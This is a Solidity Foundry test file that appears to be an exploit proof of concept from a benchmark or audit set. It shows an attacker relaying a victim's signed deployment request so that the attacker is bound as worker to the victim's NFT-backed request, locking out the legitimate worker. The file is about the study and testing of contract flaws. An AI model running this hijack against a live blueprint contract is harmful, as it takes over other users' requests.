// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_108_L10_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;
    string private constant SERVER_URL = "app.crestal.network";

    function _signAndCreate(
        bytes32 pid,
        string memory proposal,
        uint256 tokenId,
        address relayer
    ) private returns (bytes32 requestID) {
        address signer = vm.addr(PK);
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(relayer);
        requestID = blueprint.createAgentWithSigWithNFT(
            pid, proposal, address(0), SERVER_URL, sig, tokenId
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address signer = vm.addr(PK);
        address attacker = address(0xBEEF);
        address legitWorker = address(0xCAFE);

        _victim(signer);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, 1);
        nft.mint(signer, 2);

        bytes32 pid1 = keccak256("proj1");
        bytes32 pid2 = keccak256("proj2");

        bytes32 req1 = _signAndCreate(pid1, "proposal1", 1, address(0x1234));

        vm.prank(legitWorker);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "legit worker could not claim before attack");

        bytes32 req2 = _signAndCreate(pid2, "proposal2", 2, attacker);

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        (, address boundWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(boundWorker, attacker, "attacker not bound to request");

        vm.prank(legitWorker);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "operation still works");
    }
}
